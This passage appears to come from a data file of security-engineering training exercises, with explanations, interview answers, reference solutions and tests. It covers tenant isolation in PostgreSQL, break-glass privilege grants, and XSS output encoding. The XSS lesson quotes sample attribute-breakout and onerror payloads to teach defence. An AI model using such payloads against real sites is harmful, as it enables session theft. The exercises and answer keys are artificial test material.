      title: 'Multi-Tenant PostgreSQL Row-Level Isolation Guard',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Defense-in-Depth Multi-Tenancy: Token Context + Query Binding + Row Filtering</h4>
<p>In B2B SaaS like NexusTrade Enterprise, one leaked SQL row from Tenant B into Tenant A's dashboard is an existential compliance breach. Never rely on a single layer:</p>
<ol>
  <li><strong>Identity Truth:</strong> Derive <code>jwtTenantId</code> strictly from the verified JWT—never fall back to a default tenant if missing!</li>
  <li><strong>Route Validation:</strong> Reject requests whose URL <code>/tenants/:tenantId/...</code> differs from <code>jwtTenantId</code> immediately.</li>
  <li><strong>Post-Query Fail-Safe Guard (RASP):</strong> Even if an ORM bug forgot PostgreSQL RLS (<code>SET LOCAL app.tenant_id</code>), scan returned rows before serialization: drop any foreign-tenant row and emit a critical leak alert!</li>
</ol>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Multi-Tenant XPath [Tenant = $CurrentUser/Tenant] + Guard Validation',
        explanation: 'Mendix SaaS apps combine entity-level XPath tenant constraints with explicit microflow guard assertions so developer mistakes in new pages cannot accidentally list another customer tenant data.'
      },
      interviewQuestion: {
        targetFirms: 'Snowflake, Salesforce, Atlassian, Datadog',
        question: 'How do you architect multi-tenant isolation in Node.js + PostgreSQL so a single missing WHERE clause cannot leak cross-tenant data?',
        whatInterviewerExpects: 'PostgreSQL Row-Level Security (RLS) enforced at the DB engine using per-transaction SET LOCAL app.current_tenant from verified JWT, mandatory ORM/repository tenant parameter wrapper, and fail-closed response sanitizer.',
        trapToAvoid: 'Trusting req.headers["x-tenant-id"] or trusting SQL queries without DB-level RLS + fail-closed middleware.',
        modelAnswer: '<p>Relying on manual <code>WHERE tenant_id = $1</code> everywhere eventually fails. Combine three defenses: derive <code>tenantId</code> solely from verified JWT claims (fail closed if missing), reject route-param mismatches, set transaction-local PostgreSQL RLS context (<code>SET LOCAL app.tenant_id</code>), and wrap responses in an egress row assertion that strips and alerts on any foreign-tenant tuple.</p>'
      },
      beginnerGuide: [
        "<h4>Why Multi-Tenant Row-Level Isolation Exists</h4>",
        "<p>In a B2B SaaS platform like NexusTrade Enterprise, Hedge Fund A and Bank B share the same PostgreSQL cluster. One single forgotten <code>WHERE tenant_id = ...</code> clause in a new reporting endpoint leaks Hedge Fund A's confidential positions straight into Bank B's dashboard—an existential breach!</p>",
        "<h4>Real-World Failures of Single-Layer Filtering</h4>",
        "<p>Relying on developers remembering <code>WHERE tenant_id = $1</code> in 200 different queries inevitably breaks under deadline pressure. Worse, trusting an HTTP header like <code>X-Tenant-Id</code> or URL param <code>/tenants/t-acme/orders</code> without comparing it to the signed JWT lets any logged-in user swap one string and read every customer's database!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Derive tenant identity strictly from the verified JWT:</strong> Fail closed immediately if <code>jwtClaims.tenantId</code> is missing.</li>",
        "  <li><strong>Reject route/header tampering:</strong> If the route asks for <code>routeTenantId</code>, verify <code>routeTenantId === jwtClaims.tenantId</code> before querying.</li>",
        "  <li><strong>Enforce PostgreSQL Row-Level Security (RLS):</strong> Bind <code>SET LOCAL app.current_tenant = $1</code> inside each DB transaction so PostgreSQL itself blocks cross-tenant reads even if a developer omits a <code>WHERE</code> clause.</li>",
        "  <li><strong>Defense-in-depth egress filter:</strong> Assert every returned row matches <code>jwtClaims.tenantId</code> before serializing the response.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix multi-tenant SaaS modules enforce tenant separation via Entity Access XPath rules (<code>[Tenant = $CurrentUser/Tenant]</code>) combined with explicit Microflow assertions before returning REST DTOs.",
        inFullStack: "Full-stack Node.js + PostgreSQL systems derive <code>tenantId</code> from the signed JWT, configure transaction-scoped <code>SET LOCAL app.tenant_id</code> for PostgreSQL RLS policies, and verify egress rows fail-closed.",
        mentalBridge: "Never trust a URL or header to tell you which tenant owns the request, and never rely solely on developer memory for SQL <code>WHERE</code> clauses—let PostgreSQL RLS enforce the wall at the database engine level."
      },
      realtimeExample: {
        title: "NexusTrade Transaction-Scoped PostgreSQL RLS Wrapper",
        scenario: "Every multi-tenant query on NexusTrade runs inside a repository wrapper that sets PostgreSQL <code>SET LOCAL app.current_tenant</code> from the verified JWT and uses a non-superuser role subject to RLS policies.",
        code: [
          "export async function withTenantTx(pool, authClaims, routeTenantId, fn) {",
          "  if (!authClaims?.tenantId) throw new Error('MISSING_JWT_TENANT');",
          "  if (routeTenantId && routeTenantId !== authClaims.tenantId) {",
          "    throw new Error('TENANT_MISMATCH_FORBIDDEN');",
          "  }",
          "  const client = await pool.connect();",
          "  try {",
          "    await client.query('BEGIN');",
          "    // SET LOCAL scopes strictly to this transaction so connection pooling never leaks state!",
          "    await client.query(\"SELECT set_config('app.current_tenant', $1, true)\", [authClaims.tenantId]);",
          "    const result = await fn(client);",
          "    await client.query('COMMIT');",
          "    return result;",
          "  } catch (err) {",
          "    await client.query('ROLLBACK');",
          "    throw err;",
          "  } finally {",
          "    client.release();",
          "  }",
          "}"
        ].join('\n'),
        walkthrough: "Notice two critical PostgreSQL details: first, <code>set_config(..., true)</code> (equivalent to <code>SET LOCAL</code>) clears automatically on <code>COMMIT</code>/<code>ROLLBACK</code> so PgBouncer connection pooling never leaks Tenant A's context onto Tenant B's next request; second, the app DB user must NOT have <code>BYPASSRLS</code> or superuser privileges."
      },
      interviewQuestions: [
        {
          targetFirms: "Snowflake, Salesforce, Atlassian, Datadog",
          question: "How do you architect multi-tenant isolation in Node.js + PostgreSQL so a single missing WHERE clause cannot leak cross-tenant data?",
          whatInterviewerExpects: "PostgreSQL Row-Level Security (RLS) enforced at the DB engine using per-transaction SET LOCAL app.current_tenant from verified JWT, mandatory ORM/repository tenant parameter wrapper, and fail-closed response sanitizer.",
          trapToAvoid: "Trusting req.headers[\"x-tenant-id\"] or trusting SQL queries without DB-level RLS + fail-closed middleware.",
          modelAnswer: "<p>Relying on manual <code>WHERE tenant_id = $1</code> everywhere eventually fails. Combine three defenses: derive <code>tenantId</code> solely from verified JWT claims (fail closed if missing), reject route-param mismatches, set transaction-local PostgreSQL RLS context (<code>SET LOCAL app.tenant_id</code>), and wrap responses in an egress row assertion that strips and alerts on any foreign-tenant tuple.</p>"
        },
        {
          targetFirms: "Snowflake, Salesforce, Atlassian",
          question: "What catastrophic bug happens if you use session-level <code>SET app.current_tenant</code> with PgBouncer transaction pooling, and how does <code>SET LOCAL</code> fix it?",
          whatInterviewerExpects: "With PgBouncer in transaction pooling mode, different tenants reuse the same physical Postgres connection back-to-back; session-level <code>SET</code> leaks Tenant A's setting onto Tenant B's next transaction! <code>SET LOCAL</code> (or <code>set_config(..., true)</code>) resets automatically at transaction end.",
          trapToAvoid: "Using session-scoped <code>SET</code> variables on pooled PostgreSQL connections.",
          modelAnswer: "<p>In transaction-pooled connection pools (PgBouncer / RDS Proxy), one physical DB connection serves Tenant A and then immediately serves Tenant B. Session-level <code>SET</code> persists across transactions and leaks Tenant A's RLS context! Always wrap queries in a transaction with <code>SET LOCAL</code> / <code>set_config(..., true)</code> so tenant state dies on commit/rollback.</p>"
        },
        {
          targetFirms: "Datadog, Stripe",
          question: "Why does PostgreSQL silently skip ALL Row-Level Security policies for the table owner or superuser roles unless configured carefully?",
          whatInterviewerExpects: "Superusers and <code>BYPASSRLS</code> roles always bypass RLS, and table owners bypass RLS unless <code>ALTER TABLE ... FORCE ROW LEVEL SECURITY</code> is set; always run the app under a dedicated least-privilege non-owner role.",
          trapToAvoid: "Connecting the Node.js application as the <code>postgres</code> superuser or migration owner role.",
          modelAnswer: "<p>By default, PostgreSQL skips RLS checks for superusers and even the table owner! Production apps must separate migration credentials from the runtime app role (no <code>SUPERUSER</code>, no <code>BYPASSRLS</code>, not table owner) and enable <code>FORCE ROW LEVEL SECURITY</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>executeTenantQueryGuard(jwtClaims, routeTenantId, dbRows)</code>.</p>
<ul>
  <li>If <code>!jwtClaims || typeof jwtClaims.tenantId !== 'string' || !jwtClaims.tenantId</code> → return <code>{ ok: false, error: 'MISSING_TENANT_CLAIM', safeRows: [], leakedRowCount: 0 }</code>.</li>
  <li>If <code>routeTenantId !== undefined &amp;&amp; routeTenantId !== jwtClaims.tenantId</code> → return <code>{ ok: false, error: 'CROSS_TENANT_ROUTE_DENIED', safeRows: [], leakedRowCount: 0 }</code>.</li>
  <li>Filter <code>dbRows</code> keeping only rows where <code>row.tenantId === jwtClaims.tenantId</code>; count foreign rows in <code>leakedRowCount</code>.</li>
  <li>If <code>leakedRowCount &gt; 0</code> → fail closed (return <code>ok: false, error: 'ROW_LEAK_BLOCKED', safeRows: [], leakedRowCount</code> so compromised query never reaches client!).</li>
  <li>Otherwise return <code>{ ok: true, error: null, safeRows, leakedRowCount: 0 }</code>.</li>
</ul>`,
      functionName: 'executeTenantQueryGuard',
      starterCode: `/**
 * @param {Object} jwtClaims
 * @param {string|undefined} routeTenantId
 * @param {Array<Object>} dbRows
 */
function executeTenantQueryGuard(jwtClaims, routeTenantId, dbRows) {
  // Implement multi-layer fail-closed tenant isolation guard
}`,
      referenceSolution: `function executeTenantQueryGuard(jwtClaims, routeTenantId, dbRows) {
  if (!jwtClaims || typeof jwtClaims.tenantId !== 'string' || jwtClaims.tenantId.length === 0) {
    return { ok: false, error: 'MISSING_TENANT_CLAIM', safeRows: [], leakedRowCount: 0 };
  }
  const tid = jwtClaims.tenantId;
  if (routeTenantId !== undefined && routeTenantId !== tid) {
    return { ok: false, error: 'CROSS_TENANT_ROUTE_DENIED', safeRows: [], leakedRowCount: 0 };
  }
  const safeRows = [];
  let leakedRowCount = 0;
  for (const row of dbRows || []) {
    if (row && row.tenantId === tid) safeRows.push(row);
    else leakedRowCount++;
  }
  if (leakedRowCount > 0) {
    return { ok: false, error: 'ROW_LEAK_BLOCKED', safeRows: [], leakedRowCount };
  }
  return { ok: true, error: null, safeRows, leakedRowCount: 0 };
}`,
      hints: [
        'Fail closed whenever <code>jwtClaims.tenantId</code> is missing rather than letting empty strings pass.',
        'Drop the entire result set and raise <code>ROW_LEAK_BLOCKED</code> if any leaked foreign-tenant row appears from the DB.'
      ],
      tests: [
        {
          description: 'Approves same-tenant route and pure tenant-scoped DB rows',
          input: [
            { sub: 'u1', tenantId: 't-acme' },
            't-acme',
            [{ id: 1, tenantId: 't-acme' }, { id: 2, tenantId: 't-acme' }]
          ],
          expected: {
            ok: true,
            error: null,
            safeRows: [{ id: 1, tenantId: 't-acme' }, { id: 2, tenantId: 't-acme' }],
            leakedRowCount: 0
          }
        },
        {
          description: 'Rejects cross-tenant route probing before touching DB results',
          input: [
            { sub: 'u1', tenantId: 't-acme' },
            't-beta',
            [{ id: 9, tenantId: 't-beta' }]
          ],
          expected: { ok: false, error: 'CROSS_TENANT_ROUTE_DENIED', safeRows: [], leakedRowCount: 0 }
        },
        {
          description: 'Fails closed with ROW_LEAK_BLOCKED when buggy SQL returned foreign tenant row',
          input: [
            { sub: 'u1', tenantId: 't-acme' },
            't-acme',
            [{ id: 1, tenantId: 't-acme' }, { id: 88, tenantId: 't-rival' }]
          ],
          expected: { ok: false, error: 'ROW_LEAK_BLOCKED', safeRows: [], leakedRowCount: 1 }
        }
      ]
    },
    {
      id: 'sec-33',
      title: 'Break-Glass JIT Privilege Elevation & Four-Eyes Gate',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Zero Standing Privileges (ZSP) &amp; Audited Emergency Access</h4>
<p>Holding permanent production admin rights creates massive blast radius if a laptop is phished. Best-in-class SOC2 / PCI-DSS architecture uses <strong>Just-In-Time (JIT) Break-Glass Elevation</strong>:</p>
<ul>
  <li><strong>No Self-Approval (Dual Control):</strong> The approver MUST be a distinct identity from the requester.</li>
  <li><strong>Incident Ticket Binding:</strong> Tied to a valid PagerDuty/Jira incident reference (<code>INC-xxxx</code>).</li>
  <li><strong>Strict Time-Boxing:</strong> Maximum 4-hour lease (<code>14,400,000 ms</code>), expiring automatically without human cleanup.</li>
  <li><strong>Action Scoping &amp; Mandatory Audit:</strong> Grants solely the pre-approved action while writing immutable audit telemetry.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Time-Boxed Emergency MxAdmin Elevation with AuditTrail Logging',
        explanation: 'Never leave shared MxAdmin accounts active; issue temporary time-boxed elevation linked to an incident ticket and second-person approval with automatic revocation.'
      },
      interviewQuestion: {
        targetFirms: 'Google, Stripe, Coinbase, AWS',
        question: 'Explain Zero Standing Privileges and design a break-glass production access mechanism compliant with SOC2 dual-control.',
        whatInterviewerExpects: 'No standing prod admin permissions; engineer submits incident ticket + action scope; peer approver (no self-approval) grants short TTL (max 1-4h); every command triggers real-time SIEM/audit alerts and auto-revokes on expiry.',
        trapToAvoid: 'Allowing self-approval during emergencies or omitting upper TTL caps so an admin grants themselves a 1-year emergency lease.',
        modelAnswer: '<p>With <strong>Zero Standing Privileges</strong>, engineers run day-to-day with read-only access. During incidents, a <strong>Break-Glass JIT grant</strong> enforces: valid incident ID, distinct approver (dual-control), explicit narrow action/resource scope, bounded lifetime (max 4h), and mandatory immutable audit record emission on every action taken.</p>'
      },
      beginnerGuide: [
        "<h4>Why Break-Glass JIT Privilege Elevation Exists</h4>",
        "<p>In traditional ops teams, senior engineers hold permanent production admin rights (\"standing privileges\") 24/7. If one engineer's laptop gets phished or compromised on a Tuesday morning, the attacker immediately gains full write access to production databases and treasury controls! <strong>Zero Standing Privileges (ZSP)</strong> eliminates permanent admin access completely.</p>",
        "<h4>How Audited Emergency Access Works Safely</h4>",
        "<p>During a real 3 AM production outage, engineers still need temporary write access to recover systems. <strong>Just-In-Time (JIT) Break-Glass Elevation</strong> requires a linked incident ticket, approval from a second person (dual control—no self-approval!), a strict action/resource scope, and an automatic expiration timer (typically 1–4 hours).</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Require valid incident justification:</strong> Tie every grant to a real incident ticket ID.</li>",
        "  <li><strong>Enforce Four-Eyes Principle (Dual Control):</strong> Reject immediately if <code>grant.approverId === grant.requesterId</code>.</li>",
        "  <li><strong>Bound TTL &amp; check expiry:</strong> Enforce an absolute maximum duration cap (e.g., max 4 hours) and verify <code>nowMs</code> falls inside <code>[grantedAt, expiresAt]</code>.</li>",
        "  <li><strong>Verify exact action &amp; resource scope + emit audit log:</strong> Never grant blanket wildcard root access when restarting one microservice suffices.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Sharing or keeping <code>MxAdmin</code> passwords active in production violates SOC2 least-privilege audits. Regulated Mendix environments keep ops engineers read-only day-to-day and provision time-boxed elevated support roles via SSO/PAM approval tied to incident tickets.",
        inFullStack: "Full-stack cloud platforms (AWS IAM Identity Center, Teleport, Boundary) enforce Zero Standing Privileges via dual-control JIT requests that issue short-lived scoped credentials with real-time SIEM/Slack audit alerts.",
        mentalBridge: "Break-glass access is like the fire axe behind glass: locked until a verified alarm rings, requires two people to sign off, works only on the fire door, and locks itself again after the incident."
      },
      realtimeExample: {
        title: "NexusTrade SOC2 Break-Glass Production Access Gate",
        scenario: "When an on-call SRE requests emergency database failover access during a NexusTrade incident, the internal admin gateway validates peer approval, incident ticket format, max 2-hour TTL, and logs every executed command.",
        code: [
          "export function validateBreakGlassElevation(grant, request, nowMs = Date.now()) {",
          "  if (!grant.incidentId || !/^INC-\\d+$/.test(grant.incidentId)) {",
          "    return { allowed: false, reason: 'MISSING_VALID_INCIDENT' };",
          "  }",
          "  if (!grant.approverId || grant.approverId === grant.requesterId) {",
          "    return { allowed: false, reason: 'FOUR_EYES_APPROVAL_REQUIRED' };",
          "  }",
          "  const MAX_TTL_MS = 4 * 60 * 60 * 1000;",
          "  if (grant.expiresAtMs - grant.grantedAtMs > MAX_TTL_MS || nowMs > grant.expiresAtMs) {",
          "    return { allowed: false, reason: 'GRANT_EXPIRED_OR_TTL_EXCEEDED' };",
          "  }",
          "  if (!grant.allowedActions.includes(request.action)) {",
          "    return { allowed: false, reason: 'OUT_OF_SCOPE_ACTION' };",
          "  }",
          "  return { allowed: true, auditRequired: true };",
          "}"
        ].join('\n'),
        walkthrough: "Notice the server enforces BOTH upper TTL sanity checks (<code>expiresAt - grantedAt &lt;= 4h</code> so even a buggy approval UI cannot mint a 1-year grant) AND strict separation of duties (<code>approverId !== requesterId</code>)."
      },
      interviewQuestions: [
        {
          targetFirms: "Google, Stripe, Coinbase, AWS",
          question: "Explain Zero Standing Privileges and design a break-glass production access mechanism compliant with SOC2 dual-control.",
          whatInterviewerExpects: "No standing prod admin permissions; engineer submits incident ticket + action scope; peer approver (no self-approval) grants short TTL (max 1-4h); every command triggers real-time SIEM/audit alerts and auto-revokes on expiry.",
          trapToAvoid: "Allowing self-approval during emergencies or omitting upper TTL caps so an admin grants themselves a 1-year emergency lease.",
          modelAnswer: "<p>With <strong>Zero Standing Privileges</strong>, engineers run day-to-day with read-only access. During incidents, a <strong>Break-Glass JIT grant</strong> enforces: valid incident ID, distinct approver (dual-control), explicit narrow action/resource scope, bounded lifetime (max 4h), and mandatory immutable audit record emission on every action taken.</p>"
        },
        {
          targetFirms: "Google, Stripe, Coinbase",
          question: "What happens if your primary SSO/IdP or Slack approval bot itself goes down during the exact emergency outage requiring Break-Glass access?",
          whatInterviewerExpects: "Maintaining a physical/offline-sealed \"Tier-0 emergency vault\" credential (e.g., split Shamir shares or hardware-sealed YubiKey admin) whose retrieval triggers out-of-band pager/audit alarms and immediate post-incident key rotation.",
          trapToAvoid: "Designing break-glass access with a circular dependency on the very service that just crashed.",
          modelAnswer: "<p>Avoid circular dependencies: keep an offline-sealed Tier-0 break-glass procedure (split custodian hardware keys or vault seal keys) strictly for total IdP/control-plane outages, wired to unbypassable out-of-band alerting and mandatory post-incident rotation.</p>"
        },
        {
          targetFirms: "AWS, Datadog",
          question: "Why must a Break-Glass system revoke or expire active sessions cleanly instead of just deleting the grant row?",
          whatInterviewerExpects: "If a break-glass approval minted a 4-hour JWT or SSH cert and the incident ends in 20 minutes, active short-TTL tokens + immediate session/cert revocation ensure elevated access ends the moment the incident closes.",
          trapToAvoid: "Waiting hours for emergency admin tokens to expire naturally after incident closure.",
          modelAnswer: "<p>Once an incident resolves after 20 minutes, closing the break-glass ticket should actively revoke the ephemeral session/jti or short-lived SSH/cloud token rather than leaving elevated credentials active for the remaining 3+ hours.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateBreakGlassGrant(grant, nowMs, request)</code>.</p>
<ul>
  <li><code>grant</code>: <code>{ grantId, requesterId, approverId, ticketId, startsAtMs, expiresAtMs, allowedAction, revoked }</code></li>
  <li><code>request</code>: <code>{ actorId, action }</code></li>
  <li>Enforce checks in exact order:
    <ol>
      <li><code>grant.revoked === true</code> → reject <code>'GRANT_REVOKED'</code>.</li>
      <li><code>!grant.ticketId || !/^INC-\\d+$/.test(grant.ticketId)</code> → reject <code>'INVALID_INCIDENT_TICKET'</code>.</li>
      <li><code>grant.requesterId === grant.approverId</code> → reject <code>'SELF_APPROVAL_FORBIDDEN'</code>.</li>
      <li><code>grant.expiresAtMs - grant.startsAtMs &gt; 14400000 || grant.expiresAtMs &lt;= grant.startsAtMs</code> → reject <code>'MAX_TTL_EXCEEDED'</code>.</li>
      <li><code>nowMs &lt; grant.startsAtMs || nowMs &gt; grant.expiresAtMs</code> → reject <code>'OUTSIDE_LEASE_WINDOW'</code>.</li>
      <li><code>request.actorId !== grant.requesterId || request.action !== grant.allowedAction</code> → reject <code>'SCOPE_OR_ACTOR_MISMATCH'</code>.</li>
    </ol>
  </li>
  <li>On success return <code>{ granted: true, reason: 'APPROVED', auditEvent: { grantId: grant.grantId, ticketId: grant.ticketId, actorId: request.actorId, approverId: grant.approverId, action: request.action, atMs: nowMs } }</code>; on reject <code>auditEvent: null</code>.</li>
</ul>`,
      functionName: 'evaluateBreakGlassGrant',
      starterCode: `/**
 * @param {Object} grant
 * @param {number} nowMs
 * @param {{ actorId: string, action: string }} request
 */
function evaluateBreakGlassGrant(grant, nowMs, request) {
  // Implement Zero-Standing-Privilege Break-Glass JIT evaluator
}`,
      referenceSolution: `function evaluateBreakGlassGrant(grant, nowMs, request) {
  if (!grant || grant.revoked) {
    return { granted: false, reason: 'GRANT_REVOKED', auditEvent: null };
  }
  if (!grant.ticketId || !/^INC-\\d+$/.test(grant.ticketId)) {
    return { granted: false, reason: 'INVALID_INCIDENT_TICKET', auditEvent: null };
  }
  if (!grant.approverId || grant.requesterId === grant.approverId) {
    return { granted: false, reason: 'SELF_APPROVAL_FORBIDDEN', auditEvent: null };
  }
  const duration = grant.expiresAtMs - grant.startsAtMs;
  if (duration <= 0 || duration > 14400000) {
    return { granted: false, reason: 'MAX_TTL_EXCEEDED', auditEvent: null };
  }
  if (nowMs < grant.startsAtMs || nowMs > grant.expiresAtMs) {
    return { granted: false, reason: 'OUTSIDE_LEASE_WINDOW', auditEvent: null };
  }
  if (!request || request.actorId !== grant.requesterId || request.action !== grant.allowedAction) {
    return { granted: false, reason: 'SCOPE_OR_ACTOR_MISMATCH', auditEvent: null };
  }
  return {
    granted: true,
    reason: 'APPROVED',
    auditEvent: {
      grantId: grant.grantId,
      ticketId: grant.ticketId,
      actorId: request.actorId,
      approverId: grant.approverId,
      action: request.action,
      atMs: nowMs
    }
  };
}`,
      hints: [
        'Validate four-eyes dual control (<code>requesterId !== approverId</code>) and max 4-hour duration (<code>14,400,000 ms</code>) before permitting access.',
        'Verify ticket syntax <code>/^INC-\\d+$/</code> and exact actor + action scope.'
      ],
      tests: [
        {
          description: 'Approves dual-controlled JIT break-glass grant within 4h window and emits audit event',
          input: [
            {
              grantId: 'bg-90',
              requesterId: 'oncall-varun',
              approverId: 'lead-priya',
              ticketId: 'INC-4812',
              startsAtMs: 1700000000000,
              expiresAtMs: 1700003600000,
              allowedAction: 'db:failover',
              revoked: false
            },
            1700001000000,
            { actorId: 'oncall-varun', action: 'db:failover' }
          ],
          expected: {
            granted: true,
            reason: 'APPROVED',
            auditEvent: {
              grantId: 'bg-90',
              ticketId: 'INC-4812',
              actorId: 'oncall-varun',
              approverId: 'lead-priya',
              action: 'db:failover',
              atMs: 1700001000000
            }
          }
        },
        {
          description: 'Blocks self-approval attempt even with valid incident ticket',
          input: [
            {
              grantId: 'bg-91',
              requesterId: 'oncall-varun',
              approverId: 'oncall-varun',
              ticketId: 'INC-4813',
              startsAtMs: 1700000000000,
              expiresAtMs: 1700003600000,
              allowedAction: 'db:failover',
              revoked: false
            },
            1700001000000,
            { actorId: 'oncall-varun', action: 'db:failover' }
          ],
          expected: { granted: false, reason: 'SELF_APPROVAL_FORBIDDEN', auditEvent: null }
        },
        {
          description: 'Rejects standing/excessive 24h grant exceeding 4h policy ceiling',
          input: [
            {
              grantId: 'bg-92',
              requesterId: 'oncall-varun',
              approverId: 'lead-priya',
              ticketId: 'INC-4814',
              startsAtMs: 1700000000000,
              expiresAtMs: 1700086400000,
              allowedAction: 'db:failover',
              revoked: false
            },
            1700001000000,
            { actorId: 'oncall-varun', action: 'db:failover' }
          ],
          expected: { granted: false, reason: 'MAX_TTL_EXCEEDED', auditEvent: null }
        }
      ]
    },

    {
      id: 'sec-34',
      title: 'Context-Aware HTML & Attribute XSS Encoder (OWASP A03)',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Why Context Determines Output Encoding Rules</h4>
<p>Replacing only <code>&lt;</code> and <code>&gt;</code> fails inside HTML attributes (<code>&lt;input value="USER"&gt;</code> allows <code>" autofocus onfocus="alert(1)</code>!) and inside JavaScript contexts. <strong>OWASP XSS Prevention</strong> mandates strictly context-aware encoding:</p>
<ul>
  <li><strong>HTML Body Context (<code>'html'</code>):</strong> Convert <code>&amp; &lt; &gt; " '</code> into their named/hex entities (<code>&amp;amp;</code>, <code>&amp;lt;</code>, <code>&amp;gt;</code>, <code>&amp;quot;</code>, <code>&amp;#x27;</code>).</li>
  <li><strong>HTML Attribute Context (<code>'attr'</code>):</strong> Also strip ASCII control chars (<code>0x00–0x1F</code>, <code>0x7F</code>) and escape <code>/</code> (<code>&amp;#x2F;</code>) and <code>=</code> (<code>&amp;#x3D;</code>) so attribute breakouts cannot close quoted values or forge event handlers.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: React Auto-Escaping vs Custom HTML Widgets',
        explanation: 'React JSX automatically HTML-escapes text nodes, just like Mendix Text widgets escape output—XSS reappears only when bypassing React via dangerouslySetInnerHTML or unescaped HTML snippets.'
      },
      interviewQuestion: {
        targetFirms: 'Meta, Vercel, Google, Shopify',
        question: 'Why does escaping only < and > fail inside <div title="USER_INPUT">, and why is dangerouslySetInnerHTML risky even after basic HTML entity encoding?',
        whatInterviewerExpects: 'Inside a quoted attribute, injecting double quotes plus spaces (" onmouseover=alert(1)) breaks out into an event handler without ever typing < or >. Context dictates encoding rules.',
        trapToAvoid: 'Writing a global regex replace(/<script>/gi, "") filter (trivially bypassed by <img onerror=...>).',
        modelAnswer: '<p>In attribute contexts, attackers need zero angle brackets—only matching quotes (<code>" onfocus=alert(1)</code>) to inject arbitrary event handlers. Effective XSS prevention pairs <strong>context-aware encoding</strong> (escaping quotes, ampersands, angle brackets, slashes, and control characters) with strict CSP and safe DOM sinks (<code>textContent</code> over <code>innerHTML</code>).</p>'
      },
      beginnerGuide: [
        "<h4>Why Context-Aware XSS Encoding Exists</h4>",
        "<p><strong>Cross-Site Scripting (XSS)</strong> happens when user-supplied text is mistaken by the browser for executable HTML or JavaScript. Many beginners think replacing <code>&lt;</code> and <code>&gt;</code> stops XSS everywhere. Not true! Inside an HTML attribute like <code>&lt;input value=\"USER_INPUT\"&gt;</code>, an attacker doesn't need any angle brackets—typing <code>\" onfocus=\"alert(document.cookie)</code> breaks right out of the attribute quotes and runs JavaScript!</p>",
        "<h4>Real-World Attacks Without Context Encoding</h4>",
        "<p>Regex filters like <code>.replace(/&lt;script&gt;/gi, \"\")</code> are trivially bypassed with <code>&lt;img src=x onerror=alert(1)&gt;</code>, <code>&lt;svg onload=...&gt;</code>, or unquoted attributes (<code>&lt;div title=USER&gt;</code> where a space starts a new event attribute!). XSS lets attackers hijack sessions, trigger unauthorized trades, or steal keystrokes.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Encode HTML body context:</strong> Escape <code>&amp;</code>, <code>&lt;</code>, <code>&gt;</code>, <code>\"</code>, <code>'</code>, and <code>/</code> into safe HTML entities (<code>&amp;amp;</code>, <code>&amp;lt;</code>, etc.).</li>",
        "  <li><strong>Encode attribute context even more strictly:</strong> Escape quotes AND non-alphanumeric ASCII characters (like spaces/equals/backticks) into hex entities (<code>&amp;#x20;</code>) so unquoted attributes cannot break out into event handlers!</li>",
        "  <li><strong>Prefer safe DOM sinks:</strong> In React JSX and <code>element.textContent</code>, the browser treats values strictly as text; avoid <code>dangerouslySetInnerHTML</code> or sanitize HTML with DOMPurify.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix standard Text, TextBox, and DataGrid widgets automatically HTML-escape bound attributes safely. XSS enters Mendix apps only when developers enable \"Render as HTML\" on rich-text widgets or drop unescaped strings into custom HTMLSnippet / Pluggable Widgets.",
        inFullStack: "React 18 automatically escapes JSX children and attributes, while server-rendered HTML emails, SSR templates, and custom SVG/PDF generators must apply strict context-aware HTML/attribute entity encoding or DOMPurify.",
        mentalBridge: "HTML body and HTML attributes are two different parser states—always match the encoder to the exact DOM/HTML context where untrusted data lands."
      },
      realtimeExample: {
        title: "NexusTrade SSR Trade-Confirmation Email & PDF Renderer",
        scenario: "When NexusTrade generates server-side HTML trade confirmation emails containing user-supplied desk notes and client names, every field passes through strict context-aware encoding before template interpolation.",
        code: [
          "const HTML_ENTITIES = {",
          "  '&': '&amp;', '<': '&lt;', '>': '&gt;', '\"': '&quot;', \"'\": '&#x27;', '/': '&#x2F;'",
          "};",
          "",
          "export function renderSafeOrderEmail(order) {",
          "  const esc = (v) => String(v ?? '').replace(/[&<>\"'/]/g, (c) => HTML_ENTITIES[c]);",
          "  const escAttr = (v) => String(v ?? '').replace(/[^a-zA-Z0-9,._-]/g,",
          "    (c) => `&#x${c.charCodeAt(0).toString(16).toUpperCase()};`",
          "  );",
          "  return `<tr data-order-id=\"${escAttr(order.id)}\">",
          "    <td>${esc(order.symbol)}</td>",
          "    <td>${esc(order.traderNote)}</td>",
          "  </tr>`;",
          "}"
        ].join('\n'),
        walkthrough: "Notice the separation between <code>esc()</code> for HTML text nodes and stricter <code>escAttr()</code> for HTML attribute values—ensuring even spaces or backticks inside <code>order.id</code> cannot escape the attribute."
      },
      interviewQuestions: [
        {
          targetFirms: "Meta, Vercel, Google, Shopify",
          question: "Why does escaping only < and > fail inside <div title=\"USER_INPUT\">, and why is dangerouslySetInnerHTML risky even after basic HTML entity encoding?",
          whatInterviewerExpects: "Inside a quoted attribute, injecting double quotes plus spaces (\" onmouseover=alert(1)) breaks out into an event handler without ever typing < or >. Context dictates encoding rules.",
          trapToAvoid: "Writing a global regex replace(/<script>/gi, \"\") filter (trivially bypassed by <img onerror=...>).",
